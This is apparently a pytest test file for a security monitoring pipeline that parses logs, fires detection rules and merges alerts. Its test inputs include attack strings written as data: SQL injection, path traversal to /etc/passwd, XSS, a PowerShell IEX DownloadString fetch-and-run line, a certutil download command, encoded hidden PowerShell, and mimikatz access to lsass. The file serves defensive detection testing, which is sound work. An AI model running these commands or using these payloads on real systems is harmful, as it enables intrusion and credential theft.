from datetime import datetime, timedelta

import pytest

from app import models
from app.log_import import parse_logs
from app.pipeline import process_event

from .conftest import make_event


@pytest.mark.parametrize("line, expected", [
    ("Dec 10 06:55:46 srv sshd[1]: Failed password for root from 203.0.113.5 port 22 ssh2", "ssh_failed"),
    ("Dec 10 06:55:46 srv sshd[1]: Accepted password for alice from 10.0.0.2 port 22 ssh2", "login_success"),
    ("Dec 10 06:55:46 srv sudo: alice : 3 incorrect password attempts ; COMMAND=/bin/sh", "sudo_failed"),
    ("2026-06-01 10:00:00 DC01 Security Event ID 4625 An account failed to log on", "auth_failed"),
    ("2026-06-01 10:00:00 DC01 Security Event ID 1102 The audit log was cleared", "log_cleared"),
    ("2026-06-01 10:00:00 DC01 System Event ID 7045 A service was installed", "service_installed"),
    ("2026-06-01 10:00:00 DC01 Security Event ID 4720 A user account was created", "account_created"),
    ("2026-06-01 10:00:00 PC1 Defender Event ID 1116 Malware detected Trojan:Win32", "malware_detected"),
    ("Dec 10 06:55:46 srv kernel: disk update failed: timeout", "system_error"),
])
def test_log_classification(line, expected):
    assert parse_logs(line)[0]["event_type"] == expected


def test_log_parser_extracts_ip_and_user():
    spec = parse_logs("Dec 10 06:55:46 srv sshd[1]: Failed password for invalid user admin from 198.51.100.7 port 22")[0]
    assert spec["src_ip"] == "198.51.100.7"
    assert spec["user"] == "admin"
    assert spec["host"] == "srv"


def test_json_lines_only_keep_allowed_keys():
    spec = parse_logs('{"event_type":"x","source":"s","id":999,"severity":10}')[0]
    assert "id" not in spec and "severity" not in spec


def _rules_fired(db, **fields) -> set[str]:
    result, _ = process_event(db, make_event(**fields))
    return {d["rule_name"] for d in result["detections"]}


def test_ssh_bruteforce_rule(db):
    fired = _rules_fired(db, event_type="ssh_failed", src_ip="203.0.113.9", extra={"attempts": 50})
    assert "SSH Bruteforce" in fired


def test_root_login_rule(db):
    assert "Suspicious Root Login" in _rules_fired(db, event_type="login_success", user="root")


@pytest.mark.parametrize("payload", ["GET /?id=1 UNION SELECT pass", "GET /../../etc/passwd", "q=<script>alert(1)"])
def test_web_attack_rule(db, payload):
    assert "Web Attack Pattern" in _rules_fired(db, event_type="web_request", raw=payload)


def test_c2_port_rule(db):
    assert "Suspicious Outbound Port" in _rules_fired(db, event_type="network_connection", extra={"remote_port": 4444})


def test_log_cleared_and_persistence(db):
    assert "Windows Log Cleared" in _rules_fired(db, event_type="log_cleared")
    assert "Windows Service Installed" in _rules_fired(db, event_type="service_installed")


def test_benign_event_fires_nothing(db):
    assert _rules_fired(db, event_type="web_request", raw="GET /index.html HTTP/1.1") == set()


def test_multi_host_bruteforce_correlation(db):
    now = datetime.utcnow()
    fired = set()
    for i, host in enumerate(["web1", "web2", "db1"]):
        fired |= _rules_fired(db, event_type="ssh_failed", src_ip="198.51.100.1", host=host,
                              timestamp=now + timedelta(seconds=i), extra={"attempts": 1})
    assert "SSH Multi-Host Bruteforce" in fired


def test_bruteforce_then_success_chain(db):
    now = datetime.utcnow()
    for i in range(10):
        _rules_fired(db, event_type="ssh_failed", src_ip="198.51.100.2", host="srv",
                     timestamp=now + timedelta(seconds=i), extra={"attempts": 1})
    fired = _rules_fired(db, event_type="login_success", src_ip="198.51.100.2", host="srv",
                         timestamp=now + timedelta(seconds=20))
    assert "Bruteforce Success Chain" in fired


def test_correlation_ignores_old_events(db):
    now = datetime.utcnow()
    for i, host in enumerate(["a", "b"]):
        _rules_fired(db, event_type="ssh_failed", src_ip="198.51.100.3", host=host,
                     timestamp=now - timedelta(hours=1, seconds=i), extra={"attempts": 1})
    fired = _rules_fired(db, event_type="ssh_failed", src_ip="198.51.100.3", host="c", timestamp=now,
                         extra={"attempts": 1})
    assert "SSH Multi-Host Bruteforce" not in fired


def test_repeated_detections_are_merged_into_one_alert(db):
    for _ in range(25):
        process_event(db, make_event(event_type="ssh_failed", src_ip="203.0.113.50", extra={"attempts": 40}))
    alerts = db.query(models.Alert).filter_by(rule_name="SSH Bruteforce").all()
    assert len(alerts) == 1
    assert len(alerts[0].events_ids) == 25


def test_different_sources_get_separate_alerts(db):
    for ip in ("203.0.113.60", "203.0.113.61"):
        process_event(db, make_event(event_type="ssh_failed", src_ip=ip, extra={"attempts": 40}))
    assert db.query(models.Alert).filter_by(rule_name="SSH Bruteforce").count() == 2


def test_closed_alert_is_not_reused(db):
    process_event(db, make_event(event_type="ssh_failed", src_ip="203.0.113.70", extra={"attempts": 40}))
    alert = db.query(models.Alert).one()
    alert.status = "closed"
    db.commit()
    process_event(db, make_event(event_type="ssh_failed", src_ip="203.0.113.70", extra={"attempts": 40}))
    assert db.query(models.Alert).count() == 2


def test_ingest_end_to_end(client):
    body = client.post("/ingest", json={
        "source": "agent", "event_type": "ssh_failed", "src_ip": "203.0.113.80", "extra": {"attempts": 99},
    }).json()
    assert "SSH Bruteforce" in body["detections"]
    assert body["severity"] >= 8


@pytest.mark.parametrize("fields, rule", [
    ({"event_type": "process_access", "raw": "SourceImage: mimikatz.exe TargetImage: C:\\Windows\\system32\\lsass.exe"}, "LSASS Memory Access"),
    ({"event_type": "remote_thread", "raw": "CreateRemoteThread"}, "Remote Thread Injection"),
    ({"event_type": "process_create", "raw": "powershell.exe -nop -w hidden -encodedcommand SQBFAFgA"}, "Suspicious PowerShell"),
    ({"event_type": "powershell_script", "raw": "IEX (New-Object Net.WebClient).DownloadString('http://x')"}, "Suspicious PowerShell"),
    ({"event_type": "process_create", "raw": "certutil.exe -urlcache -split -f http://x/a.exe"}, "LOLBin Proxy Execution"),
    ({"event_type": "file_share_access", "raw": "\\\\*\\ADMIN$ PSEXESVC.exe"}, "Admin Share Access"),
    ({"event_type": "registry_change", "raw": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\evil"}, "Registry Run Key Persistence"),
    ({"event_type": "rdp_logon", "src_ip": "45.155.205.1"}, "RDP Logon From Internet"),
    ({"event_type": "account_created", "raw": "new user: name=backdoor"}, "Windows New Account"),
    ({"event_type": "cron_modified"}, "Cron Job Modified"),
])
def test_sigma_style_rules(db, fields, rule):
    assert rule in _rules_fired(db, **fields)


@pytest.mark.parametrize("fields", [
    {"event_type": "process_create", "raw": "C:\\Windows\\System32\\notepad.exe report.txt"},
    {"event_type": "process_access", "raw": "TargetImage: C:\\Windows\\explorer.exe"},
    {"event_type": "file_share_access", "raw": "\\\\*\\IPC$ srvsvc"},
    {"event_type": "rdp_logon", "src_ip": "10.0.0.5"},
])
def test_sigma_style_rules_ignore_benign(db, fields):
    assert _rules_fired(db, **fields) == set()


def test_http_flood_correlation(db):
    now = datetime.utcnow()
    fired = set()
    for i in range(125):
        fired |= _rules_fired(db, event_type="web_request", src_ip="45.155.205.99", raw="GET / HTTP/1.1",
                              timestamp=now + timedelta(milliseconds=i * 100))
    assert "HTTP Flood" in fired


def test_windows_event_classified_by_channel():
    from app.windows_events import classify
    assert classify("Microsoft-Windows-Sysmon/Operational", 10) == "process_access"
    assert classify("Security", 4625) == "auth_failed"
    assert classify("Application", 1) == "windows_event"
